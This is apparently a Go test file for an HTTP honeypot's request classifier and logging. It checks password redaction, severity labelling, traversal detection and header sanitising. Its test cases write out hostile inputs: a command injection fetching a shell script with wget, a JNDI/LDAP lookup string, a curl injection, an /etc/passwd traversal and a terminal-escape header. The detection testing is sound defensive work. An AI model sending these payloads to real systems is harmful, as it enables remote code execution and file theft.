package honeypot

import (
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/f-bahesna/ai-honeypot-lab/internal/events"
)

func TestHTTP_LoginAttemptNeverStoresPassword(t *testing.T) {
	rec, mem := newRecorder()
	h := (&HTTP{Rec: rec}).Handler()
	form := url.Values{"username": {"admin"}, "password": {"hunter2-secret"}}
	req := httptest.NewRequest("POST", "/login", strings.NewReader(form.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	w := httptest.NewRecorder()
	h.ServeHTTP(w, req)

	if w.Code != http.StatusUnauthorized || !strings.Contains(w.Body.String(), "Invalid username") {
		t.Fatalf("got %d %q", w.Code, w.Body.String())
	}
	if w.Header().Get("Server") != fakeServer {
		t.Error("missing fake Server header")
	}
	evs := mem.Events()
	if len(evs) != 1 || evs[0].Type != events.TypeHoneypotAuthAttempt {
		t.Fatalf("events %+v", evs)
	}
	e := evs[0]
	if e.Attributes["username"] != "admin" || e.Attributes["password_len"] != "14" {
		t.Errorf("attrs %v", e.Attributes)
	}
	for k, v := range e.Attributes {
		if strings.Contains(v, "hunter2") {
			t.Fatalf("password leaked in attribute %s", k)
		}
	}
}

func TestHTTP_ClassifiesRequests(t *testing.T) {
	cases := []struct {
		method, target, body, ua string
		wantCode                 int
		wantInd                  string
		wantSev                  events.Severity
	}{
		{"GET", "/", "", "curl/8", 200, "", events.SeverityLow},
		{"GET", "/admin", "", "", 200, "", events.SeverityLow},
		{"GET", "/.env", "", "", 404, "sensitive_path", events.SeverityMedium},
		{"GET", "/cgi-bin/ping?ip=1.1.1.1%3Bwget%20http%3A%2F%2F203.0.113.10%2Fx.sh", "", "", 404, "command_injection", events.SeverityHigh},
		{"GET", "/", "", "${jndi:ldap://203.0.113.10/a}", 200, "jndi_lookup", events.SeverityHigh},
		{"POST", "/api/exec", "cmd=%3Bcurl+203.0.113.10", "", 404, "command_injection", events.SeverityHigh},
		{"POST", "/api/raw", "%zz;wget x", "", 404, "command_injection", events.SeverityHigh}, // undecodable body still checked raw
	}
	for _, tc := range cases {
		t.Run(tc.method+" "+tc.target, func(t *testing.T) {
			rec, mem := newRecorder()
			req := httptest.NewRequest(tc.method, tc.target, strings.NewReader(tc.body))
			req.Header.Set("User-Agent", tc.ua)
			w := httptest.NewRecorder()
			(&HTTP{Rec: rec}).Handler().ServeHTTP(w, req)
			if w.Code != tc.wantCode {
				t.Errorf("code %d want %d", w.Code, tc.wantCode)
			}
			evs := mem.Events()
			if len(evs) != 1 {
				t.Fatalf("want 1 event, got %d", len(evs))
			}
			if evs[0].Attributes["indicator"] != tc.wantInd || evs[0].Severity != tc.wantSev {
				t.Errorf("got indicator=%q sev=%s", evs[0].Attributes["indicator"], evs[0].Severity)
			}
		})
	}
}

// Path traversal must reach the classifier un-cleaned, over a real socket.
func TestHTTP_SeesRawTraversalOverNetwork(t *testing.T) {
	rec, mem := newRecorder()
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- (&HTTP{Rec: rec}).Serve(ctx, ln) }()

	conn, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	_, _ = io.WriteString(conn, "GET /static/../../etc/passwd HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	_, _ = io.ReadAll(conn)
	conn.Close()
	cancel()
	if err := <-done; err != nil {
		t.Fatal(err)
	}
	evs := mem.Events()
	if len(evs) != 1 || evs[0].Attributes["indicator"] != "path_traversal" {
		t.Fatalf("events %+v", evs)
	}
}

func TestHTTP_BodyLimitAndAttackerTextCleaned(t *testing.T) {
	rec, mem := newRecorder()
	big := strings.Repeat("A", maxHTTPBody*2)
	req := httptest.NewRequest("POST", "/upload", strings.NewReader(big))
	req.Header.Set("User-Agent", "evil\x1b[2J\r\nINJECTED")
	(&HTTP{Rec: rec}).Handler().ServeHTTP(httptest.NewRecorder(), req)
	e := mem.Events()[0]
	if len(e.Attributes["body"]) > events.MaxAttrValueLen {
		t.Errorf("body attr %d bytes", len(e.Attributes["body"]))
	}
	if strings.ContainsAny(e.Attributes["user_agent"], "\x1b\r\n") {
		t.Errorf("control chars kept: %q", e.Attributes["user_agent"])
	}
}

func TestHTTP_ServeReturnsListenerError(t *testing.T) {
	rec, _ := newRecorder()
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	ln.Close()
	ctx, cancel := context.WithTimeout(context.Background(), time.Second)
	defer cancel()
	if err := (&HTTP{Rec: rec}).Serve(ctx, ln); err == nil {
		t.Fatal("want error")
	}
}
